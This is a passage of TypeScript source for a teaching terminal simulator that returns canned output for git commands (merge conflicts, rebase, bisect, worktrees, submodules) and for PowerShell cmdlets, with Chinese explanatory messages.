      return result(state, [{ text: `On branch ${state.branch}\nYou have unmerged paths.\n  (fix conflicts and run "git commit")\n  (use "git merge --abort" to abort the merge)\n\nUnmerged paths:\n  (use "git add <file>..." to mark resolution)\n\tboth modified:   ${state.conflict.file}` }], "看到了未解决的冲突：同一个文件两边都改了", "work", "git-status");
    }
    if (state.conflict && state.conflict.resolved) {
      return result(state, [{ text: `On branch ${state.branch}\nAll conflicts fixed but you are still merging.\n  (use "git commit" to conclude the merge)\n\nChanges to be committed:\n\tmodified:   ${state.conflict.file}` }], "冲突已经解决，就差收尾提交这一步", "work", "git-status");
    }
    const files = Object.keys(state.files);
    const tracked = state.commits.length > 0;
    const staged = state.staged;
    const notStaged = state.modified.filter((f) => !staged.includes(f));
    const untracked = tracked ? [] : files.filter((f) => !staged.includes(f));
    const lines = [`On branch ${state.branch}`];
    if (!tracked) lines.push("", "No commits yet");
    if (staged.length) {
      lines.push("", "Changes to be committed:");
      staged.forEach((f) => lines.push(`\t${tracked ? "modified:  " : "new file:  "}${f}`));
    }
    if (notStaged.length) {
      lines.push("", "Changes not staged for commit:");
      notStaged.forEach((f) => lines.push(`\tmodified:  ${f}`));
    }
    if (untracked.length) {
      lines.push("", "Untracked files:");
      untracked.forEach((f) => lines.push(`\t${f}`));
    }
    if (!staged.length && !notStaged.length && !untracked.length) lines.push("nothing to commit, working tree clean");
    return result(state, [{ text: lines.join("\n") }], "查看了工作区状态，识别出待处理文件", "work", "git-status");
  }
  if (command.startsWith("git add")) {
    const target = command.split(/\s+/).slice(2).join(" ");
    const files = Object.keys(state.files);
    const picked = !target || target === "." || target === "-A" || target === "-a"
      ? files
      : files.filter((f) => f === target);
    state.staged = [...new Set([...state.staged, ...picked])];
    // 冲突期 add 过的文件就是「已标记解决」—— 这是 git 的规矩，不是教学简化
    if (state.conflict && picked.length) state.conflict = { ...state.conflict, resolved: true };
    if (!picked.length) return result(state, [err(`fatal: pathspec '${target}' did not match any files`)], "要暂存的文件不存在", "stage", "error");
    return result(state, [], `暂存了 ${picked.join("、")}，等待提交`, "stage", "git-add");
  }
  if (command.startsWith("git edit")) { const file = command.split(/\s+/)[2] || "app.js"; if (!state.modified.includes(file)) state.modified.push(file); if (state.conflict) state.conflict = { ...state.conflict, resolved: true }; return result(state, [{ text: `(teaching simulation) ${file} modified in the working tree` }], `工作区的 ${file} 出现了新变更`, "work", "git-edit"); }
  if (command === "git diff" || command.startsWith("git diff ")) {
    const stat = command.includes("--stat");
    const range = command.split(/\s+/).find((p) => p.includes(".."));
    if (range) {
      const [a, b] = range.split("..");
      for (const br of [a, b]) {
        if (br && br !== "HEAD" && !(br in state.branches)) {
          return result(state, [err(`fatal: ambiguous argument '${range}': unknown revision or path not in the working tree.`)], "要对比的分支不存在", "local", "error");
        }
      }
      if (stat) {
        return result(state, [{ text: ` app.js     | 4 ++--\n config.yml | 2 +-\n 2 files changed, 3 insertions(+), 3 deletions(-)` }], `统计了 ${a} 与 ${b} 之间的差异`, "local", "git-diff-stat");
      }
      return result(state, [{ text: `diff --git a/app.js b/app.js\nindex 1a2b3c4..5d6e7f8 100644\n--- a/app.js\n+++ b/app.js\n@@ -1,3 +1,3 @@\n- console.log('ops lab');\n+ console.log('new feature');\ndiff --git a/config.yml b/config.yml\nindex 3c4d5e6..7f8a9b0 100644\n--- a/config.yml\n+++ b/config.yml\n@@ -1,2 +1,2 @@\n-port: 3000\n+port: 8080` }], `对比了 ${a} 与 ${b} 两个分支`, "local", "git-diff-branch");
    }
    if (stat) {
      if (!state.modified.length) return result(state, [], "工作区没有未提交的改动", "work", "git-diff");
      return result(state, [{ text: ` ${state.modified[0]} | 2 +-\n 1 file changed, 1 insertion(+), 1 deletion(-)` }], "用统计模式查看了改动", "work", "git-diff");
    }
    const file = state.modified[0];
    if (!state.modified.length) return result(state, [], "工作区没有未提交的改动", "work", "git-diff");
    return result(state, [{ text: `diff --git a/${file} b/${file}\nindex 1a2b3c4..5d6e7f8 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,3 +1,3 @@\n- console.log('ops lab');\n+ console.log('new feature');` }], "查看了工作区与最近提交之间的差异", "work", "git-diff");
  }
  if (command.startsWith("git commit")) {
    const hit = command.match(/-m\s+(?:"([^"]+)"|'([^']+)'|(\S+))/);
    const msg = hit ? hit[1] || hit[2] || hit[3] : "update project";
    // 冲突没解决不许提交（真机同款报错）；解决后这次提交就是「合并收尾」
    if (state.conflict && !state.conflict.resolved) {
      return result(state, [
        err("error: Committing is not possible because you have unmerged files."),
        err("hint: Fix them up in the work tree, and then use 'git add <file>'"),
        err("hint: Mark the conflict as resolved with 'git add', then run 'git commit' to conclude the merge."),
      ], "冲突还没解决，这次提交被挡下了", "stage", "error");
    }
    if (state.conflict && state.conflict.resolved && state.conflict.kind === "merge") {
      const mergeFile = state.conflict.file;
      const hash = Math.random().toString(16).slice(2, 9);
      state.commits.push({ hash, message: msg, branch: state.branch, files: [mergeFile] });
      state.branches[state.branch] = hash;
      state.conflict = null;
      state.staged = [];
      state.modified = [];
      return result(state, [ok(`[${state.branch} ${hash}] ${msg}`)], "解决了冲突并完成合并提交，这次合并正式收尾", "local", "git-commit");
    }
    if (state.conflict) state.conflict = null;
    const hash = Math.random().toString(16).slice(2, 9);
    // 记下这个提交动了哪些文件：后面判断合并是否冲突要用
    state.commits.push({ hash, message: msg, branch: state.branch, files: [...state.modified] });
    state.branches[state.branch] = hash;
    state.staged = [];
    state.modified = [];
    return result(state, [ok(`[${state.branch} ${hash}] ${msg}`)], "把暂存区快照保存成了一个本地版本节点", "local", "git-commit");
  }
  if (command === "git branch" || command === "git branch --list") return result(state, [{ text: Object.keys(state.branches).map((b) => b === state.branch ? `* ${b}` : `  ${b}`).join("\n") }], "列出了所有分支", "branches", "git-branch-list");
  if (command.startsWith("git branch -d") || command.startsWith("git branch -D")) {
    // 分支名要跳过 -d/-D 这类开关
    const name = command.split(/\s+/).filter((p) => !p.startsWith("-")).slice(2).join(" ");
    if (!name || !(name in state.branches)) return result(state, [err(`error: branch '${name || ""}' not found.`)], "要删除的分支不存在", "branches", "error");
    if (name === state.branch) return result(state, [err(`error: cannot delete branch '${name}' checked out at '${state.cwd}'`)], "不能删除当前所在的分支", "branches", "error");
    const was = String(state.branches[name] || "0000000").slice(0, 7);
    delete state.branches[name];
    return result(state, [{ text: `Deleted branch ${name} (was ${was}).` }], `清理了已合并的分支 ${name}`, "branches", "git-branch-delete");
  }
  if (command.startsWith("git branch ")) {
    const name = command.split(/\s+/).slice(2).join(" ");
    state.branches[name] = state.branches[state.branch];
    return result(state, [], `从 ${state.branch} 分叉创建了 ${name} 分支`, "branches", "git-branch");
  }
  if (command.startsWith("git switch ") || (command.startsWith("git checkout ") && !command.includes("--"))) {
    const name = command.split(/\s+/).slice(2).join(" ");
    if (!(name in state.branches)) return result(state, [err(`fatal: invalid reference: ${name}`)], `分支 ${name} 不存在`, "branches", "error");
    state.branch = name;
    return result(state, [ok(`Switched to branch '${name}'`)], `HEAD 切换到了 ${name}`, "branches", name === "main" ? "git-switch-main" : "git-switch");
  }
  if (command === "git merge --abort") {
    // 合并到一半不想玩了：abort 把一切拉回合并前 —— 这是逃生门，必须教
    if (state.conflict?.kind === "merge") {
      state.conflict = null;
      state.staged = [];
      state.modified = [];
      return result(state, [], "放弃了这次合并：工作区和分支都回到了合并前的样子", "branches", "git-merge-abort");
    }
    return result(state, [err("fatal: There is no merge to abort (MERGE_HEAD missing).")], "当前没有进行到一半的合并可以放弃", "branches", "error");
  }
  if (command.startsWith("git merge ")) {
    const name = command.split(/\s+/)[2];
    if (!name || !(name in state.branches)) return result(state, [err(`merge: ${name || ""} - not something we can merge`)], "要合并的分支不存在", "branches", "error");
    const latestOn = (br: string) => state.commits.filter((c) => c.branch === br).at(-1);
    const ours = latestOn(state.branch);
    const theirs = latestOn(name);
    // 两边都在动同一个文件 → 真机上就是冲突
    const shared = (ours?.files || []).filter((f) => (theirs?.files || []).includes(f));
    if (shared.length) {
      state.conflict = { kind: "merge", file: shared[0], theirs: name, resolved: false };
      return result(state, [
        info(`Auto-merging ${shared[0]}`),
        // 冲突提示用 alert：这一关要的就是「看到冲突」，命令本身不算敲错
        alert(`CONFLICT (content): Merge conflict in ${shared[0]}`),
        alert("Automatic merge failed; fix conflicts and then commit the result."),
      ], `合并 ${name} 时撞上冲突，需要手动解决`, "branches", "git-conflict");
    }
    const hash = Math.random().toString(16).slice(2, 9);
    state.commits.push({ hash, message: `Merge branch '${name}'`, branch: state.branch, files: [...(theirs?.files || [])] });
    state.branches[state.branch] = hash;
    return result(state, [ok("Merge made by the 'ort' strategy.")], `把 ${name} 合并进了 ${state.branch}`, "branches", "git-merge");
  }
  if (command.startsWith("git log")) {
    if (!state.commits.length) return result(state, [err(`fatal: your current branch '${state.branch}' does not have any commits yet`)], "仓库里还没有任何提交", "local", "error");
    const graph = command.includes("--graph");
    const oneline = command.includes("--oneline");
    const pretty = command.match(/--pretty=format:["']?([^"'\s]+(?:\s[^"'\s]+)*)["']?/)?.[1];
    const author = command.match(/--author=["']?([^"'\s]+)/)?.[1];
    const onlyFile = command.match(/\s--\s+(\S+)/)?.[1];
    let commits = state.commits.slice().reverse();
    // 这个教学仓库里的提交作者永远是 student，所以 --author 只在作者不匹配时把结果过滤空
    if (author) {
      const wanted = author.toLowerCase().replace(/["']/g, "");
      const known = ["student", "git-student", "ops"];
      if (!known.some((k) => k.includes(wanted) || wanted.includes(k))) commits = [];
    }
    if (onlyFile) commits = commits.filter((c) => !c.files?.length || c.files.includes(onlyFile));
    if (!commits.length) return result(state, [], "筛选条件下没有匹配的提交", "local", "git-log");
    const headBranch = state.branch;
    const rows = commits.map((c) => {
      const short = c.hash.slice(0, 7);
      // 记录哪些分支指向这个提交，HEAD 指向当前分支
      const at = Object.entries(state.branches).filter(([, h]) => h === c.hash).map(([b]) => (b === headBranch ? `HEAD -> ${b}` : b));
      const refs = at.length ? ` (${at.join(", ")})` : "";
      if (pretty) return `${pretty.replace("%h", short).replace("%s", c.message)}`;
      if (oneline) return `${graph ? "* " : ""}${short}${refs} ${c.message}`;
      return `${graph ? "* " : ""}commit ${c.hash}${refs}\nAuthor: Student <student@ops-lab.local>\nDate:   ${new Date().toISOString().slice(0, 10)}\n\n    ${c.message}`;
    });
    return result(state, [{ text: rows.join("\n") }], `查看了提交历史${graph ? "（图形模式）" : ""}${onlyFile ? `，只看 ${onlyFile}` : ""}`, "local", "git-log");
  }
  if (command.startsWith("git show")) { return result(state, [{ text: `commit ${state.commits.at(-1)?.hash || "none"}\nAuthor: student <student@ops-lab>\nDate: ${new Date().toISOString()}\n\n    ${state.commits.at(-1)?.message || "initial commit"}\n\ndiff --git a/app.js b/app.js\n+ console.log('new feature');` }], "查看了提交的详细修改内容", "local", "git-show"); }
  if (command.startsWith("git remote add")) { state.remote = command.split(/\s+/).at(-1) || "https://example.com/demo.git"; return result(state, [], "把本地仓库连接到了远程仓库", "remote", "git-remote"); }
  if (command === "git remote -v" || command === "git remote") { return result(state, state.remote ? [{ text: `origin  ${state.remote} (fetch)\norigin  ${state.remote} (push)` }] : [], "查看了远程仓库配置", "remote", "git-remote-v"); }
  if (command.startsWith("git push")) return result(state, [ok(`To ${state.remote || "origin"}\n   main -> main`)], "把本地提交同步到了远程仓库", "remote", "git-push");
  if (command === "git pull") return result(state, [info("Already up to date.")], "检查并同步了远程团队更新", "remote", "git-pull");
  if (command === "git fetch" || command.startsWith("git fetch")) return result(state, [{ text: `From ${state.remote || "https://git.ops-lab.local/student/ops-lab"}\n * branch            main       -> FETCH_HEAD` }], "获取了远程更新但没有合并到本地", "remote", "git-fetch");
  if (command.startsWith("git rebase")) {
    // rebase 也会撞冲突，同样有 --abort 逃生门和 --continue 收尾 —— 流程和 merge 是一套
    if (command.includes("--abort")) {
      if (state.conflict?.kind === "rebase") {
        state.conflict = null;
        return result(state, [], "放弃了这次变基，回到变基前的状态", "branches", "git-rebase-abort");
      }
      return result(state, [err("fatal: no rebase in progress.")], "当前没有进行中的变基可以放弃", "branches", "error");
    }
    if (command.includes("--continue")) {
      if (state.conflict?.kind === "rebase" && state.conflict.resolved) {
        state.conflict = null;
        return result(state, [ok(`Successfully rebased and updated refs/heads/${state.branch}.`)], "解决完冲突，变基正式收尾", "branches", "git-rebase");
      }
      if (state.conflict?.kind === "rebase") return result(state, [err("error: you must edit all merge conflicts and then mark them as resolved using git add")], "冲突还没解决，变基停在这里", "branches", "error");
      return result(state, [err("fatal: no rebase in progress.")], "当前没有进行中的变基", "branches", "error");
    }
    // 正常变基：两边改了同一个文件就撞冲突（和 merge 同一条判据）
    const target = command.split(/\s+/)[2] || "";
    if (target && target in state.branches) {
      const latestOn = (br: string) => state.commits.filter((c) => c.branch === br).at(-1);
      const ours = latestOn(state.branch);
      const theirs = latestOn(target);
      const shared = (ours?.files || []).filter((f) => (theirs?.files || []).includes(f));
      if (shared.length) {
        state.conflict = { kind: "rebase", file: shared[0], theirs: target, resolved: false };
        return result(state, [
          info(`Auto-merging ${shared[0]}`),
          alert(`CONFLICT (content): Merge conflict in ${shared[0]}`),
          alert(`error: could not apply ${(ours?.hash || "").slice(0, 7)}... ${ours?.message || ""}`.trim()),
          info('hint: Resolve all conflicts manually, mark them as resolved with "git add"'),
          info('hint: then run "git rebase --continue".'),
          info('hint: To abort and get back to the state before "git rebase", run "git rebase --abort".'),
        ], `变基 ${target} 时撞上冲突：解决后用 --continue 收尾，或 --abort 逃生`, "branches", "git-conflict");
      }
    }
    return result(state, [ok("Successfully rebased and updated refs/heads/main.")], "把本地提交变基到了远程之上", "branches", "git-rebase");
  }
  if (command.startsWith("git reset")) { state.staged = []; return result(state, [], command.includes("--soft") ? "回退了提交但保留了修改" : "把文件从暂存区移回工作区", "stage", "git-reset"); }
  if (command.startsWith("git checkout --")) { const file = command.split(/\s+/)[2] || "app.js"; state.modified = state.modified.filter((f) => f !== file); return result(state, [], "把文件恢复到了上次提交的状态", "work", "git-checkout"); }
  if (command === "git revert HEAD" || command.startsWith("git revert")) { const hash = Math.random().toString(16).slice(2, 9); state.commits.push({ hash, message: "Revert previous commit", branch: state.branch }); return result(state, [ok(`[${state.branch} ${hash}] Revert previous commit`)], "安全地撤销了一次提交", "local", "git-revert"); }
  if (command === "git stash") { state.modified = []; return result(state, [ok("Saved working directory and index state WIP on main")], "把未完成的修改暂存到了储藏区", "work", "git-stash"); }
  if (command === "git stash list") return result(state, [{ text: "stash@{0}: WIP on main: abc1234 initial commit" }], "查看了储藏列表", "work", "git-stash-list");
  if (command === "git stash pop") { state.modified.push("app.js"); return result(state, [ok("On branch main\nChanges not staged for commit:\n  modified: app.js")], "恢复了最近的储藏", "work", "git-stash-pop"); }
  if (command === "git tag" || command === "git tag --list" || command === "git tag -l") {
    const names = Object.keys(state.tags || {});
    if (!names.length) return result(state, [], "还没有打任何标签", "local", "git-tag-list");
    return result(state, [{ text: names.join("\n") }], "列出了所有标签", "local", "git-tag-list");
  }
  if (command.startsWith("git tag -a")) {
    const ann = command.match(/-a\s+(\S+)/)?.[1] || "v1.1";
    const msg = command.match(/-m\s+(?:"([^"]+)"|'([^']+)'|(\S+))/);
    state.tags = { ...(state.tags || {}), [ann]: msg ? msg[1] || msg[2] || msg[3] : "" };
    return result(state, [], `创建了带说明的标签 ${ann}`, "local", "git-tag");
  }
  if (command.startsWith("git tag ")) {
    const tag = command.split(/\s+/)[2] || "v1.0";
    state.tags = { ...(state.tags || {}), [tag]: "" };
    return result(state, [], `给当前提交打上了 ${tag} 标签`, "local", "git-tag");
  }
  if (command.startsWith("git cherry-pick")) return result(state, [{ text: `[${state.branch} ${Math.random().toString(16).slice(2, 9)}] cherry-picked change`, tone: "success" }], "从其他分支拣选了一个提交", "local", "git-cherry-pick");
  if (command.startsWith("git blame")) return result(state, [{ text: "abc1234 student 2026-09-10 initial commit\ndef5678 student 2026-09-10 add login form" }], "查看了文件的逐行修改记录", "local", "git-blame");
  if (command === "git reflog") return result(state, [{ text: "abc1234 HEAD@{0}: commit: initial version\ndef5678 HEAD@{1}: commit: update app\nghi9012 HEAD@{2}: reset: moving to HEAD~1" }], "查看了所有 HEAD 移动记录", "local", "git-reflog");
  if (command.startsWith("git config")) {
    const parts = command.split(/\s+/).slice(2);
    const config = state.gitConfig || (state.gitConfig = {});
    if (!parts.length || parts.includes("--list") || parts.includes("-l")) {
      const rows = Object.entries(config).map(([k, v]) => `${k}=${v}`);
      return result(state, [{ text: rows.join("\n") }], "查看了 Git 配置", "local", "git-config");
    }
    if (parts.length === 1) {
      return result(state, config[parts[0]] ? [{ text: config[parts[0]] }] : [err(`error: key does not contain a section: ${parts[0]}`)], "读取了单个配置项", "local", "git-config");
    }
    const [key, ...rest] = parts;
    config[key] = rest.join(" ").replace(/^["']|["']$/g, "");
    return result(state, [], `把配置 ${key} 设置成 ${config[key]}`, "local", "git-config-set");
  }
  if (command.startsWith("git bisect")) {
    const sub = command.split(/\s+/)[2] || "";
    const bisect = state.bisect || null;
    if (sub === "start") {
      state.bisect = { phase: "need-bad", remaining: 6, candidate: "" };
      return result(state, [{ text: "status: waiting for both good and bad commits" }], "开启了二分查找模式", "local", "git-bisect");
    }
    if (sub === "reset") {
      state.bisect = null;
      return result(state, [{ text: `Previous HEAD position was ${bisect?.candidate || "9f1c2ab"}\nSwitched to branch '${state.branch}'` }], "退出了二分查找，HEAD 归位", "local", "git-bisect");
    }
    if (sub !== "bad" && sub !== "good") {
      return result(state, [{ text: "usage: git bisect [start|bad|good|reset|log] <commit>" }], "提示了 bisect 的用法", "local", "git-bisect");
    }
    if (!bisect || bisect.phase === "need-bad") {
      if (sub === "bad") {
        state.bisect = { phase: "need-good", remaining: 6, candidate: "" };
        return result(state, [{ text: "status: waiting for a good commit to be marked" }], "把当前提交标记为有 bug，还缺一个 good", "local", "git-bisect");
      }
      return result(state, [err("You need to start by 'git bisect start'")], "还没开启 bisect", "local", "error");
    }
    if (bisect.phase === "need-good") {
      if (sub === "good") {
        state.bisect = { phase: "searching", remaining: 4, candidate: "9f1c2ab" };
        return result(state, [info("Bisecting: 4 revisions left to test after this (roughly 2 steps)"), { text: "[9f1c2ab] fix payment timeout" }], "标定了正常提交，二分查找开始", "local", "git-bisect");
      }
      return result(state, [{ text: "status: waiting for a good commit to be marked" }], "还在等一个 good 提交", "local", "git-bisect");
    }
    const remaining = Math.max(0, bisect.remaining - 1);
    const candidate = `c${Math.random().toString(16).slice(2, 8)}`;
    state.bisect = { phase: "searching", remaining, candidate };
    if (!remaining) {
      return result(state, [{ text: `${candidate} is the first bad commit\ncommit ${candidate}\n    tweak cache ttl` }], "定位到了第一个坏提交", "local", "git-bisect");
    }
    return result(state, [info(`Bisecting: ${remaining} revisions left to test after this (roughly ${Math.ceil(Math.log2(remaining + 1))} steps)`), { text: `[${candidate}] update config` }], `标记为 ${sub}，范围继续缩小`, "local", "git-bisect");
  }
  if (command.startsWith("git clone")) return result(state, [ok("Cloning into 'my-project'...\nremote: Counting objects: 100.\nReceiving objects: 100% (100/100), done.")], "克隆了远程仓库", "remote", "git-clone");
  if (command.startsWith("git worktree")) {
    const parts = command.split(/\s+/);
    const sub = parts[2] || "";
    if (sub === "add") {
      const dir = parts.slice(3).find((p) => !p.startsWith("-")) || "../feature-dir";
      const br = parts.slice(4).find((p) => !p.startsWith("-")) || state.branch;
      if (!(br in state.branches)) return result(state, [err(`fatal: invalid reference: ${br}`)], `分支 ${br} 不存在`, "local", "error");
      state.worktrees = { ...(state.worktrees || {}), [dir]: br };
      return result(state, [info(`Preparing worktree (checking out '${br}')`)], `新建了工作树 ${dir}，检出 ${br}`, "local", "git-worktree-add");
    }
    if (sub === "list") {
      const rows = Object.entries(state.worktrees || { "~/project": state.branch })
        .map(([dir, br]) => `${dir}  ${String(state.branches[br] || "0000000").slice(0, 7)} [${br}]`);
      return result(state, [{ text: rows.join("\n") }], "列出了所有工作树", "local", "git-worktree-list");
    }
    return result(state, [{ text: "usage: git worktree add <path> <branch>\n   or: git worktree list" }], "提示了 worktree 的用法", "local", "git-worktree");
  }
  if (command.startsWith("git submodule add")) {
    const parts = command.split(/\s+/);
    const dir = parts.at(-1) || "libs/utils";
    const url = parts[3] || "https://example.com/lib.git";
    state.submodules = { ...(state.submodules || {}), [dir]: Math.random().toString(16).slice(2, 9) };
    return result(state, [
      ok(`Cloning into '${dir}'...`),
      { text: "remote: Enumerating objects: 24, done.\nReceiving objects: 100% (24/24), done." },
    ], `把 ${url} 添加为子模块 ${dir}`, "local", "git-submodule-add");
  }
  if (command.startsWith("git submodule status")) {
    const subs = Object.entries(state.submodules || {});
    if (!subs.length) return result(state, [], "当前仓库没有子模块", "local", "git-submodule-status");
    return result(state, [{ text: subs.map(([dir, hash]) => ` ${hash} ${dir} (heads/main)`).join("\n") }], "查看了子模块状态", "local", "git-submodule-status");
  }
  if (command.startsWith("git submodule")) {
    return result(state, [{ text: "usage: git submodule [add|status|update|init] <repository> [<path>]" }], "提示了 submodule 的用法", "local", "git-submodule");
  }
  if (command.startsWith("git gc")) return result(state, [ok("Counting objects: 100% done.\nCompressing objects: 100% done.")], "执行了垃圾回收和压缩", "local", "git-gc");
  if (command.startsWith("git count-objects")) return result(state, [{ text: "count: 15\nsize: 126 KiB" }], "查看了对象统计", "local", "git-count");
  if (command.startsWith("git fsck")) return result(state, [ok("Checking object directories: 100% done.\nChecking objects: 100% done.\nDangling objects: 0")], "检查了仓库完整性", "local", "git-fsck");
  if (command.startsWith("git clean")) {
    const dry = command.includes("-n") || command.includes("--dry-run");
    const untracked = Object.keys(state.files).filter((f) => !state.staged.includes(f) && !state.commits.some((c) => !c.files?.length || c.files.includes(f)));
    const list = untracked.length ? untracked : ["build/", "debug.log"];
    const rows = list.map((f) => `${dry ? "Would remove" : "Removing"} ${f}`);
    if (!dry) for (const f of list) delete state.files[f];
    return result(state, [{ text: rows.join("\n") }], dry ? "预览了将被清理的未追踪文件" : "清理了未追踪的文件", "work", "git-clean");
  }
  if (command.startsWith("git restore")) {
    const stagedOnly = command.includes("--staged");
    const file = command.split(/\s+/).filter((p) => !p.startsWith("-")).slice(2).join(" ") || "app.js";
    if (stagedOnly) state.staged = state.staged.filter((f) => f !== file);
    else state.modified = state.modified.filter((f) => f !== file);
    return result(state, [], stagedOnly ? `把 ${file} 从暂存区撤了出来` : `把 ${file} 恢复到上次提交的状态`, "work", "git-restore");
  }
  // 关卡里会用 shell 命令看 .git 目录里的东西，真机上这也是普通文件操作
  if (/^\s*(ls|ll)\b/.test(command) && command.includes(".git/hooks")) {
    return result(state, [{ text: "applypatch-msg.sample\tpre-merge-commit.sample\tpre-rebase.sample\ncommit-msg.sample\t\tpre-push.sample\t\tpre-receive.sample\npost-update.sample\tpre-commit.sample\tupdate.sample" }], "查看了 hooks 目录里的示例脚本", "local", "git-hook-ls");
  }
  if (/^\s*cat\b/.test(command) && command.includes("pre-commit.sample")) {
    return result(state, [{ text: "#!/bin/sh\n#\n# An example hook script to verify what is about to be committed.\n# Called by \"git commit\" with no arguments.\n#\n# To enable this hook, rename this file to \"pre-commit\".\n\nexec git diff --check" }], "查看了 pre-commit 示例脚本", "local", "git-hook-cat");
  }
  if (command === "git help") return result(state, [{ text: "usage: git <command> [<args>]\n\nThese are the teaching commands available in this lab:\n\n   init       status     add        commit     diff\n   log        show       branch     switch     merge\n   stash      tag        reset      revert     checkout\n   remote     push       pull       fetch      rebase\n   cherry-pick  blame    reflog     config     bisect\n   clone      worktree   gc         fsck       clean\n   restore" }], "查看了支持的命令", "terminal", "help");
  return result(state, [err(`git: '${command.replace("git ", "")}' is not a git command. See 'git --help'.`)], "Git 命令未识别", "terminal", "error");
}

// ─── Windows Executor ────────────────────────────────────────

function executeWindows(command: string, state: ShellState): CommandResult {
  // (Select-String ...).Count 这种写法开头有个括号，先剥掉才能认出 cmdlet
  const [rawCmd, ...args] = command.split(/\s+/);
  const cmd = rawCmd.replace(/^\(+/, "");
  const alias = cmd === "pwd" ? "Get-Location" : cmd === "dir" || cmd === "ls" ? "Get-ChildItem" : cmd === "cd" ? "Set-Location" : cmd === "type" ? "Get-Content" : cmd;
  /** C:\OpsLab\Training\Logs\app.log 和 Logs/app.log 都能读到同一个文件 */
  const winFile = (target?: string) => (target ? state.files[target] ?? state.files[target.replace(/\\/g, "/")] : undefined);
  /** 从参数里挑出文件名：跳过 -ItemType / -Name 这类选项和它们后面的值 */
  const winNameArg = (list: string[]) => {
    for (let i = 0; i < list.length; i += 1) {
      if (list[i].startsWith("-")) { if (list[i] !== "-Force" && list[i] !== "-Recurse") i += 1; continue; }
      return list[i];
    }
    return undefined;
  };
  if (alias === "Get-Location") return result(state, [{ text: state.cwd }], "确认了当前 PowerShell 路径", "path", "win-location");
  if (alias === "Get-ChildItem" && command.includes("env:")) return result(state, [{ text: "Name                           Value\n----                           -----\nPATH                           C:\\Windows\\system32;...\nUSERNAME                       Student\nCOMPUTERNAME                  OPS-LAB\nOS                             Windows Server 2022\nOPS_LAB                        training" }], "查看了所有环境变量", "terminal", "win-env-list");
  if (alias === "Get-ChildItem") {
    if (/\\Logs$/.test(state.cwd)) return result(state, [{ text: "Mode   LastWriteTime       Length Name\nd----  2026-09-10              archive\n-a---  2026-09-10       148    app.log\n-a---  2026-09-10       102    system.log" }], "列出了 Logs 目录里的日志文件", "filesystem", "win-list");
    return result(state, [{ text: "Mode   LastWriteTime       Length Name\nd----  2026-09-10              Logs\n-a---  2026-09-10        42    readme.txt\n-a---  2026-09-10        28    config.json" }], "列出了当前目录文件", "filesystem", "win-list");
  }
  if (alias === "Set-Location") { state.cwd = args[0] === ".." ? "C:\\OpsLab" : args[0] === "Logs" ? "C:\\OpsLab\\Training\\Logs" : args[0] || state.cwd; return result(state, [], `切换到了 ${state.cwd}`, "path", "win-cd"); }
  if (alias === "New-Item") {
    const name = args[args.indexOf("-Name") + 1] || winNameArg(args) || "notes.txt";
    state.files[name] = "";
    return result(state, [{ text: `    Directory: ${state.cwd}\n\nMode   LastWriteTime       Length Name\n----   -------------       ------ ----\n-a---  2026-09-10 10:24        0 ${name}` }], `在当前 Windows 目录创建了 ${name}`, "filesystem", "win-new");
  }
  if (alias === "Copy-Item") { const target = args[1] || "notes.bak"; state.files[target] = state.files[args[0]] || ""; return result(state, [], `复制了 ${args[0] || "notes.txt"} → ${target}`, "filesystem", "win-copy"); }
  if (alias === "Move-Item") { const target = args[1] || "moved.txt"; delete state.files[args[0]]; state.files[target] = ""; return result(state, [], `移动/重命名了文件`, "filesystem", "win-move"); }
  if (alias === "Remove-Item") { const name = args.find((a) => !a.startsWith("-")) || args[0] || ""; delete state.files[name]; return result(state, [], `删除了 ${name}`, "filesystem", "win-remove"); }
  if (alias === "Get-Content") return result(state, [{ text: winFile(args[0]) || "Windows operations training log\nStatus: Ready" }], `读取了 ${args[0] || "readme.txt"}`, "file", "win-content");
  if (alias === "Get-Acl") {
    const target = args.find((a) => !a.startsWith("-")) || "readme.txt";
    return result(state, [{ text: `    Directory: C:\\OpsLab\\Training\n\nPath        Owner            Access\n----        -----            ------\n${target.padEnd(12)}OPS-LAB\\Student  BUILTIN\\Administrators Allow  FullControl\n                             NT AUTHORITY\\SYSTEM Allow  FullControl\n                             OPS-LAB\\Student Allow  ReadAndExecute, Write` }], `看到了 ${target} 的 ACL：谁能读、谁能写`, "file", "win-acl");
  }
  if (alias === "Get-Item") {
    const target = args.find((a) => !a.startsWith("-")) || "readme.txt";
    if (command.includes("Select-Object")) return result(state, [{ text: "Attributes\n----------\n   Archive" }], `只挑了 Attributes 属性：Archive 表示这是个普通文档文件`, "file", "win-attrib");
    return result(state, [{ text: `    Directory: C:\\OpsLab\\Training\n\nMode   LastWriteTime       Length Name\n----   -------------       ------ ----\n-a---  2026-09-10 09:12        42 ${target}` }], `看到了 ${target} 的属性`, "file", "win-attrib");
  }
  if (cmd.startsWith("$env:")) { const name = cmd.replace("$env:", "").replace(/=.*$/, ""); if (command.includes("=")) return result(state, [], "设置了自定义环境变量", "terminal", "win-env-set"); return result(state, [{ text: name.toUpperCase() === "PATH" ? "C:\\Windows\\system32;C:\\Windows;C:\\OpsLab" : name.toUpperCase() === "USERNAME" ? "Student" : name.toUpperCase() === "COMPUTERNAME" ? "OPS-LAB" : name.toUpperCase() === "OS" ? "Windows Server 2022" : "" }], `读取了环境变量 ${name}`, "terminal", "win-env"); }
  if (alias === "Get-Process") {
    const procs = [
      { handles: 412, cpu: 2.4, id: 3392, name: "powershell" },
      { handles: 811, cpu: 1.1, id: 2208, name: "explorer" },
      { handles: 206, cpu: 0.4, id: 1064, name: "W32Time" },
      { handles: 328, cpu: 3.8, id: 1800, name: "chrome" },
      { handles: 511, cpu: 5.2, id: 2456, name: "msedge" },
    ];
    if (command.includes("Where-Object")) {
      const rows = procs.filter((p) => p.cpu > 1);
      return result(state, [{ text: `Handles  CPU(s)   Id  ProcessName\n-------  ------   --  -----------\n${rows.map((p) => `${String(p.handles).padEnd(9)}${String(p.cpu).padEnd(8)} ${String(p.id).padEnd(3)} ${p.name}`).join("\n")}` }], "筛掉了 CPU 占用不到 1 秒的进程", "processes", "win-where");
    }
    if (command.includes("Sort-Object")) {
      const first = Number(command.match(/-First\s+(\d+)/)?.[1] || procs.length);
      const rows = [...procs].sort((a, b) => b.cpu - a.cpu).slice(0, first);
      return result(state, [{ text: `Handles  CPU(s)   Id  ProcessName\n-------  ------   --  -----------\n${rows.map((p) => `${String(p.handles).padEnd(9)}${String(p.cpu).padEnd(8)} ${String(p.id).padEnd(3)} ${p.name}`).join("\n")}` }], `按 CPU 从高到低排好序${first < procs.length ? `，只看前 ${first} 个` : ""}`, "processes", "win-sort");
    }
